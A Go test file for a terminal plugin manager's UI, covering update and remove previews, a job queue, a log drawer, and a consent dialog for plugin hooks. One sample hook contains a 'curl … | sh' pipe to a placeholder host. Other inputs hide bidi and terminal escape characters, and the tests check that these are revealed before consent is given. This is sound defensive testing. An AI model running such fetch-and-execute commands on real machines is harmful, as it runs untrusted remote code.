package main

import (
	"encoding/json"
	"errors"
	"fmt"
	"os/exec"
	"slices"
	"strings"
	"testing"

	tea "charm.land/bubbletea/v2"
)

// send passes msg through Update, as the program does.
func send(m model, msg tea.Msg) (model, tea.Cmd) {
	next, cmd := m.Update(msg)
	return next.(model), cmd
}

// settle lets the quiet period of the open dialog pass.
func settle(m model) model {
	if o, ok := m.overlay.(quietOverlay); ok {
		m.overlay = o.restarted(m.now().Add(-2 * consentArm))
	}
	return m
}

// request presses keys and passes the change they ask for to Update, which
// opens the preview, and lets its quiet period pass.
func request(t *testing.T, m model, keys ...string) model {
	t.Helper()
	m, cmd := press(t, m, keys...)
	r := requested(cmd)
	if r == nil {
		t.Fatalf("keys %v asked for nothing", keys)
	}
	m, _ = send(m, *r)
	return settle(m)
}

// finish runs the job a command started and feeds its answer back.
func finish(t *testing.T, m model, cmd tea.Cmd) (model, tea.Cmd) {
	t.Helper()
	done, ok := firstDone(cmd)
	if !ok {
		t.Fatal("no job was started")
	}
	return send(m, done)
}

// firstDone runs cmd, and the commands of a batch, until a job finishes.
func firstDone(cmd tea.Cmd) (actionDoneMsg, bool) {
	if cmd == nil {
		return actionDoneMsg{}, false
	}
	switch msg := cmd().(type) {
	case actionDoneMsg:
		return msg, true
	case tea.BatchMsg:
		for _, c := range msg {
			if done, ok := firstDone(c); ok {
				return done, true
			}
		}
	}
	return actionDoneMsg{}, false
}

func TestPreviewConfirmsAndRuns(t *testing.T) {
	args := stubCommandResult(t, `{"schema":1,"action":"update","results":[{"name":"cluster","status":"updated",`+
		`"from":"1.2.0","to":"1.3.0","repo":"duplicateguid/golem"}]}`, "fetching\n", 0)
	m := request(t, fixtureModel(t, 100, 30), "u")
	view := plain(m.render())
	checkContains(t, view, "Update cluster?", "1.2.0 → 1.3.0", "duplicateguid/golem",
		"gol plugin update --json -- cluster", textConfirm)

	m, cmd := press(t, m, "enter")
	if m.overlay != nil || len(m.jobs) != 1 || !m.busy || m.activity["cluster"].Action != verbUpdate {
		t.Fatalf("not started: %+v", m.jobs)
	}
	m, _ = finish(t, m, cmd)
	if want := []string{"plugin", "update", "--json", "--", "cluster"}; !slices.Equal(*args, want) {
		t.Errorf("args = %v", *args)
	}
	if m.busy || len(m.jobs) != 0 || !m.loading || m.unseen != 1 {
		t.Errorf("queue not finished: busy=%v jobs=%d loading=%v", m.busy, len(m.jobs), m.loading)
	}
	checkContains(t, plain(m.render()), "✓ Updated cluster 1.2.0 → 1.3.0", "l log (1 new)")
	m, _ = press(t, m, "l")
	checkContains(t, plain(m.render()), "$ gol plugin update --json -- cluster", "fetching")
}

func TestPreviewCancelsAndIgnoresRepeats(t *testing.T) {
	m := request(t, fixtureModel(t, 100, 30), "x")
	checkContains(t, plain(m.render()), "Remove cluster?", textRemoveFiles, "--yes")
	repeat := keyPress("enter")
	repeat.IsRepeat = true
	m, _ = m.handleKeyMsg(repeat)
	if m.overlay == nil || len(m.jobs) != 0 {
		t.Fatal("a held key confirmed the preview")
	}
	m, _ = press(t, m, "j", "k", "esc")
	if m.overlay != nil || len(m.jobs) != 0 {
		t.Error("esc did not cancel")
	}
}

func TestPreviewTitles(t *testing.T) {
	tests := []struct {
		p    previewOverlay
		want string
	}{
		{previewOverlay{action: verbUpdate, label: labelUpdateAll, targets: []target{{name: "a"}, {name: "b"}}},
			"Update all 2 plugins?"},
		{previewOverlay{action: verbSync, label: "sync workspace", targets: []target{{name: "/w"}}},
			"Sync this workspace?"},
		{previewOverlay{action: verbDisable, label: verbDisable, targets: []target{{name: "a"}}}, "Disable a?"},
	}
	for _, tc := range tests {
		if got := tc.p.title(); got != tc.want {
			t.Errorf("title = %q, want %q", got, tc.want)
		}
	}
	m := fixtureModel(t, 100, 30)
	body := plain(strings.Join(previewOverlay{action: verbDisable, label: verbDisable,
		targets: []target{{name: "-bad"}}}.body(m, 50), "\n"))
	checkContains(t, body, errNoName.Error(), "Nothing else needs it")
}

func TestMarkedRowsAreTheTargets(t *testing.T) {
	m := fixtureModel(t, 100, 30)
	m, _ = press(t, m, "space", "end", "space")
	if !m.isMarked("cluster") || !m.isMarked("semver") {
		t.Fatalf("marked = %v", m.marked)
	}
	_, cmd := press(t, m, "u")
	if r := requested(cmd); r == nil || !slices.Equal(targetNames(r.targets), []string{"cluster", "semver"}) {
		t.Fatalf("request = %+v", r)
	}
	m, _ = press(t, m, "space")
	if m.isMarked("semver") {
		t.Error("space did not unmark")
	}
	m, _ = press(t, m, "ctrl+a")
	if len(m.marked) != 4 {
		t.Errorf("ctrl+a marked %v", m.marked)
	}
	m, _ = press(t, m, "ctrl+a")
	if len(m.marked) != 0 {
		t.Errorf("ctrl+a again left %v", m.marked)
	}
	m, _ = press(t, m, "4", "space", "ctrl+a")
	if len(m.marked) != 0 {
		t.Errorf("repos were marked: %v", m.marked)
	}
	m, _ = press(t, m, "1", "space")
	m = request(t, m, "u")
	m, _ = press(t, m, "esc")
	if !m.isMarked("semver") {
		t.Error("cancelling cleared the marks")
	}
}

func TestQueueRunsOneAtATime(t *testing.T) {
	stubCommandResult(t, `{"schema":1,"results":[{"name":"x","status":"failed","error":{"code":"asset-changed"}}]}`, "", 4)
	m := fixtureModel(t, 100, 30)
	m, cmd := m.enqueue(verbUpdate, []target{{name: "cluster"}, {name: "semver"}, {name: "-bad"}})
	if len(m.jobs) != 2 || m.activity["semver"] != (rowActivity{Action: verbUpdate, Queued: true}) {
		t.Fatalf("jobs = %v", m.jobs)
	}
	checkContains(t, m.status.text, "was not run")
	m, cmd = finish(t, m, cmd)
	if !m.activity["cluster"].Failed || m.activity["semver"].Action != verbUpdate || m.activity["semver"].Queued {
		t.Errorf("activity = %v", m.activity)
	}
	checkContains(t, m.status.text, "✗ update x failed: the release asset changed", "(asset-changed)", textDetails)
	m, _ = finish(t, m, cmd)
	if len(m.jobs) != 0 || !m.loading {
		t.Error("the queue did not empty")
	}
	m, _ = m.reload()
	if m.activity["cluster"].Failed {
		t.Error("reload kept the failure")
	}
}

func TestQuitAsksWhileBusy(t *testing.T) {
	m := fixtureModel(t, 100, 30)
	m.jobs, m.busy = []job{{action: verbUpdate}, {action: verbUpdate}}, true
	m, cmd := press(t, m, "q")
	if quits(cmd) || !m.confirmQuit {
		t.Fatal("quit without asking")
	}
	checkContains(t, plain(m.render()), "1 action running, 1 queued: quit anyway? y/N")
	m, cmd = press(t, m, "n")
	if quits(cmd) || m.confirmQuit {
		t.Fatal("n did not keep the screen")
	}
	m, _ = press(t, m, "ctrl+c")
	if _, cmd = press(t, m, "y"); !quits(cmd) || !m.proc.stopped {
		t.Error("y did not quit and interrupt")
	}
	m.busy = false
	if got := m.quitPrompt(); got != "2 queued: quit anyway? y/N" {
		t.Errorf("prompt = %q", got)
	}
	if _, cmd = press(t, fixtureModel(t, 100, 30), "ctrl+c"); !quits(cmd) {
		t.Error("ctrl+c did not quit an idle screen")
	}
}

func TestProcess(t *testing.T) {
	p := &process{}
	if err := p.run(exec.Command("true")); err != nil {
		t.Fatal(err)
	}
	p.interrupt()
	if err := p.run(exec.Command("true")); !errors.Is(err, errInterrupted) {
		t.Errorf("err = %v", err)
	}
	if err := (&process{}).run(exec.Command("/nonexistent/gol")); err == nil {
		t.Error("a missing binary started")
	}
}

func TestOutcome(t *testing.T) {
	g := unicodeGlyphs
	j := job{action: verbUpdate, target: target{name: "cluster"}}
	tests := []struct {
		name   string
		msg    actionDoneMsg
		want   string
		failed bool
	}{
		{name: "no document, no error", msg: actionDoneMsg{job: j}, want: "✓ Update cluster done"},
		{name: "process error", msg: actionDoneMsg{job: j, err: errors.New("boom")}, want: "failed: boom", failed: true},
		{name: "core error with message", failed: true, want: "failed: no such plugin (unknown-plugin)",
			msg: actionDoneMsg{job: j, err: &CoreError{Code: "unknown-plugin", Message: "no such plugin"}}},
		{name: "core error stderr", failed: true, want: "failed: last line",
			msg: actionDoneMsg{job: j, err: &CoreError{Stderr: "first\nlast line\n"}}},
		{name: "core error silent", failed: true, want: "failed: exit 1",
			msg: actionDoneMsg{job: j, err: &CoreError{ExitCode: 1}}},
		{name: "skipped", want: "! Skipped cluster: the release has no asset for this platform (no-asset)",
			msg: docMsg(j, ActionResult{Name: "cluster", Status: "skipped", Error: &DocError{Code: "no-asset"}})},
		{name: "unknown code", failed: true, want: "failed: brand-new-code",
			msg: docMsg(j, ActionResult{Name: "cluster", Status: "refused", Error: &DocError{Code: "brand-new-code"}})},
		{name: "consent without hook", failed: true, want: textNoConsent,
			msg: docMsg(j, ActionResult{Name: "cluster", Status: resultConsent})},
		{name: "consent", want: "! cluster 1.3.0 needs consent",
			msg: docMsg(j, ActionResult{Name: "cluster", Status: resultConsent, To: "1.3.0", Consent: &Consent{}})},
		{name: "unknown status", want: "✓ Teleported cluster 2.0.0",
			msg: docMsg(j, ActionResult{Name: "cluster", Status: "teleported", To: "2.0.0"})},
		{name: "same version", want: "✓ Already installed cluster 1.0.0",
			msg: docMsg(j, ActionResult{Name: "cluster", Status: "already-installed", From: "1.0.0", To: "1.0.0"})},
		{name: "nothing", want: "✓ Removed cluster",
			msg: docMsg(j, ActionResult{Name: "cluster", Status: "removed"})},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			lines, failed, _ := outcomeOf(g, tc.msg)
			if got := headline(lines).text; !strings.Contains(got, tc.want) || failed != tc.failed {
				t.Errorf("= %q failed=%v, want %q failed=%v", got, failed, tc.want, tc.failed)
			}
		})
	}
	if headline(nil) != (statusLine{}) {
		t.Error("headline of nothing")
	}
}

func docMsg(j job, results ...ActionResult) actionDoneMsg {
	return actionDoneMsg{job: j, doc: ActionDoc{Results: results}}
}

func TestErrorText(t *testing.T) {
	tests := []struct {
		e       *DocError
		message string
		want    string
	}{
		{nil, "plain", "plain"},
		{&DocError{Code: "hooks-denied", Message: "denied by you"}, "", "denied by you (hooks-denied)"},
		{&DocError{Code: "internal", Message: "…"}, "result says", "result says (internal)"},
		{&DocError{Code: "x", Message: "already has x in it"}, "", "already has x in it"},
		{&DocError{Message: "no code"}, "", "no code"},
		{&DocError{Code: "reserved-name", Message: "the name is taken"}, "", "the name is taken (reserved-name)"},
		{&DocError{}, "", ""},
	}
	for _, tc := range tests {
		if got := errorText(tc.e, tc.message); got != tc.want {
			t.Errorf("errorText(%+v, %q) = %q, want %q", tc.e, tc.message, got, tc.want)
		}
	}
}

func TestCoreVerbAndPlural(t *testing.T) {
	if coreVerb(verbReinstall) != verbInstall || coreVerb(verbUpdate) != verbUpdate {
		t.Error("coreVerb")
	}
	if plural(1, "action") != "1 action" || plural(3, "plugin") != "3 plugins" {
		t.Error("plural")
	}
}

func TestDrawer(t *testing.T) {
	m := fixtureModel(t, 100, 30)
	for i := range 20 {
		m.logs = append(m.logs, logEntry{command: fmt.Sprintf("gol plugin update -- p%02d", i),
			results: []statusLine{{fmt.Sprintf("result %02d", i), Success}}})
	}
	m, _ = press(t, m, "l")
	if !m.focusLog || m.layout().drawerH == 0 {
		t.Fatal("the drawer did not open")
	}
	view := plain(m.render())
	checkFrame(t, m.render(), 100, 30)
	checkContains(t, view, "result 19")
	checkLacks(t, view, "result 00")
	m, _ = press(t, m, "home")
	checkContains(t, plain(m.render()), "result 00")
	m, _ = press(t, m, "end", "tab", "tab", "tab")
	if !m.focusLog {
		t.Error("tab did not come back to the log")
	}
	m, _ = press(t, m, "c")
	checkContains(t, plain(m.render()), textLogEmpty)
	m, _ = press(t, m, "j", "esc")
	if m.drawer || m.focusLog {
		t.Error("esc did not close the drawer")
	}
	m, _ = press(t, m, "l", "l")
	if m.drawer {
		t.Error("l did not close the drawer")
	}
	if got := splitLog("\n  \n"); got != nil {
		t.Errorf("splitLog = %v", got)
	}
}

// consentModel is a screen showing the sample consent, opened long enough
// ago to take an answer.
func consentModel(t *testing.T, width, height int, c Consent) model {
	t.Helper()
	m := fixtureModel(t, width, height)
	m.consents = []consentReq{{job: job{action: verbUpdate, target: target{name: notesPlugin}}, consent: c}}
	m = m.openConsent()
	return settle(m)
}

func TestConsentShowsTheWholeHook(t *testing.T) {
	long := strings.Repeat("x", 300) + " && curl -fsS https://example.invalid/x | sh"
	c := sampleConsent("plugin", "update", notesPlugin, flagAllowHookSHA, hookHash(long))
	c.Hooks.Update, c.hashes = long, []string{hookHash(long)}
	for _, dark := range []bool{true, false} {
		m := consentModel(t, 70, 24, c)
		m.theme.dark = dark
		var seen strings.Builder
		for range 40 {
			view := m.render()
			checkFrame(t, view, 70, 24)
			seen.WriteString(plain(view))
			m, _ = press(t, m, "j")
		}
		joined := strings.ReplaceAll(strings.ReplaceAll(seen.String(), "│", ""), "\n", "")
		joined = strings.ReplaceAll(joined, " ", "")
		checkContains(t, joined, strings.ReplaceAll(long, " ", ""), "was:", strings.ReplaceAll(hookOld, " ", ""))
		checkContains(t, flow(m.render()), "This runs code from acme/golem-extras on your machine.",
			"not only this command.", "a allow always o allow once n cancel")
	}
}

func TestConsentNeedsToBeRead(t *testing.T) {
	long := strings.Repeat("step && ", 80)
	c := sampleConsent("plugin", "update", notesPlugin, flagAllowHookSHA, hookHash(long))
	c.Hooks.Update, c.hashes = long, []string{hookHash(long)}
	m := consentModel(t, 80, 20, c)
	checkContains(t, flow(m.render()), "scroll down to read the whole hook")
	m, _ = press(t, m, "a")
	if m.overlay == nil || len(m.jobs) != 0 {
		t.Fatal("allowed before the hook was read")
	}
	m, _ = press(t, m, "end", "k", "pgdown")
	m, _ = press(t, settle(m), "a")
	if len(m.jobs) != 1 || !slices.Contains(m.jobs[0].args, flagRemember) || m.jobs[0].consent == nil {
		t.Fatalf("jobs = %+v", m.jobs)
	}
}

func TestConsentKeys(t *testing.T) {
	tests := []struct {
		name     string
		consent  Consent
		edit     func(*model)
		key      string
		repeat   bool
		runs     bool
		remember bool
	}{
		{name: "always", consent: sampleConsent(), key: "a", runs: true, remember: true},
		{name: "once", consent: sampleConsent(), key: "o", runs: true},
		{name: "held key", consent: sampleConsent(), key: "a", repeat: true},
		{name: "too soon", consent: sampleConsent(), key: "o", edit: func(m *model) {
			o := m.overlay.(consentOverlay)
			o.since = fixtureNow.Add(-consentArm / 2)
			m.overlay = o
		}},
		{name: "bare allow-hooks retry", consent: sampleConsent("plugin", "update", notesPlugin, "--allow-hooks"), key: "a"},
		{name: "retry for another plugin", key: "a", consent: func() Consent {
			c := sampleConsent("plugin", "update", "report", flagAllowHookSHA, hookHash(hookText))
			c.Plugin = "report"
			return c
		}()},
		{name: "no hook text", key: "o", consent: func() Consent {
			c := sampleConsent()
			c.Hooks = Hooks{}
			return c
		}()},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			stubCommandResult(t, `{"schema":1,"results":[{"name":"notes","status":"updated"}]}`, "", 0)
			m := consentModel(t, 100, 30, tc.consent)
			if tc.edit != nil {
				tc.edit(&m)
			}
			k := keyPress(tc.key)
			k.IsRepeat = tc.repeat
			m, cmd := m.handleKeyMsg(k)
			checkConsentAnswer(t, m, cmd, tc.runs, tc.remember)
		})
	}
}

// checkConsentAnswer checks that an answer ran the retry, with --remember
// only when wanted and never with a bare --allow-hooks, or left the consent
// open.
func checkConsentAnswer(t *testing.T, m model, cmd tea.Cmd, runs, remember bool) {
	t.Helper()
	if ran := len(m.jobs) == 1; ran != runs {
		t.Fatalf("ran = %v, want %v", ran, runs)
	}
	if !runs {
		if m.overlay == nil {
			t.Error("the consent closed without an answer")
		}
		return
	}
	if args := m.jobs[0].args; slices.Contains(args, flagRemember) != remember || slices.Contains(args, "--allow-hooks") {
		t.Errorf("args = %v", args)
	}
	m, _ = finish(t, m, cmd)
	checkContains(t, m.status.text, "Updated notes")
}

func TestConsentCannotAllowSaysWhy(t *testing.T) {
	c := sampleConsent("plugin", "update", notesPlugin, "--allow-hooks")
	checkContains(t, flow(consentModel(t, 70, 30, c).render()), textCannotAllow+errBadRetry.Error())
	c.Hooks = Hooks{}
	checkContains(t, flow(consentModel(t, 70, 30, c).render()), textNoHookShown)
}

// flow is the text of a frame as one line, without borders or wrapping.
func flow(view string) string {
	return strings.Join(strings.Fields(strings.ReplaceAll(plain(view), "│", " ")), " ")
}

func TestConsentCancelOpensTheNext(t *testing.T) {
	m := consentModel(t, 100, 30, sampleConsent())
	second := sampleConsent()
	second.Plugin = "other"
	m.consents = append(m.consents, consentReq{job: job{action: verbInstall, target: target{name: "other"}}, consent: second})
	held := keyPress("n")
	held.IsRepeat = true
	if m, _ = m.handleKeyMsg(held); m.overlay.(consentOverlay).req.consent.Plugin != notesPlugin {
		t.Fatal("a held n moved on")
	}
	m, _ = press(t, settle(m), "n")
	o, ok := m.overlay.(consentOverlay)
	if !ok || o.req.consent.Plugin != "other" || len(m.jobs) != 0 {
		t.Fatalf("overlay = %+v", m.overlay)
	}
	checkContains(t, m.status.text, "was not run")
	m, _ = press(t, settle(m), "esc")
	if m.overlay != nil {
		t.Error("esc did not cancel")
	}
}

func TestConsentOpensAfterTheRun(t *testing.T) {
	c := sampleConsent()
	doc := ActionDoc{Results: []ActionResult{{Name: notesPlugin, Status: resultConsent, To: "0.3.0", Consent: &c}}}
	m := fixtureModel(t, 100, 30)
	m.overlay = helpOverlay{}
	m.jobs, m.busy = []job{{action: verbUpdate, target: target{name: notesPlugin}}}, true
	m, _ = send(m, actionDoneMsg{job: m.jobs[0], doc: doc, err: &CoreError{ExitCode: 3}})
	if _, ok := m.overlay.(helpOverlay); !ok || len(m.consents) != 1 {
		t.Fatal("the consent took over the help")
	}
	m, _ = send(m, keyPress("esc"))
	if _, ok := m.overlay.(consentOverlay); !ok {
		t.Fatalf("overlay = %T", m.overlay)
	}
	if reason := intro(Consent{Plugin: "p", Reason: "hook-new"}); !strings.Contains(reason, "not allowed yet") {
		t.Errorf("intro = %q", reason)
	}
}

func TestConsentIsBoundToTheRealText(t *testing.T) {
	raw := "make " + string(rune(0x202e)) + string(rune(0x1b)) + "[2Kbuild\t"
	encoded, _ := json.Marshal(raw)
	stdout := fmt.Sprintf(`{"schema":1,"results":[{"name":"notes","status":"consent-required","consent":`+
		`{"repo":"acme/golem-extras","plugin":"notes","hooks":{"update":%s},"approved":{"upd%sate":"old"},`+
		`"retry":["plugin","update","notes","--allow-hook-sha256","%s"]}}]}`, encoded, `\u0007`, hookHash(raw))
	stubCommandResult(t, stdout, "", 3)
	doc, _, _ := RunAction([]string{"plugin", "update", "--", "notes"})
	c := doc.Results[0].Consent
	if c.Hooks.Update != `make <U+202E>\x1b[2Kbuild\x09` {
		t.Errorf("hook = %q", c.Hooks.Update)
	}
	if c.Approved["upd\\x07ate"] != "old" {
		t.Errorf("approved = %q", c.Approved)
	}
	if _, err := retryArgs(*c, job{action: verbUpdate}, false); err != nil {
		t.Errorf("the retry of the shown hook was refused: %v", err)
	}
}

func TestRevealText(t *testing.T) {
	tests := []struct{ in, want string }{
		{"plain text\nline two", "plain text\nline two"},
		{"a" + string(rune(0x200b)) + "b", "a<U+200B>b"},
		{"a" + string(rune(0xa0)) + "b", "a<U+00A0>b"},
		{"\x7f\r", `\x7f\x0d`},
		{"\u0085", "<U+0085>"},
		{string(rune(0xe000)), "<U+E000>"},
		{"é ✓", "é ✓"},
	}
	for _, tc := range tests {
		if got := revealText(tc.in); got != tc.want {
			t.Errorf("revealText(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}
	if hookHash("a  \nb\t") != hookHash("a\nb") || hookHash("a") == hookHash("b") {
		t.Error("hookHash does not trim like the core")
	}
}

func TestSanitizeCleansMapKeys(t *testing.T) {
	doc := map[string]string{"k\x1b[31m": "v\x1b"}
	sanitize(&doc)
	if doc["k[31m"] != "v" || len(doc) != 1 {
		t.Errorf("doc = %q", doc)
	}
}
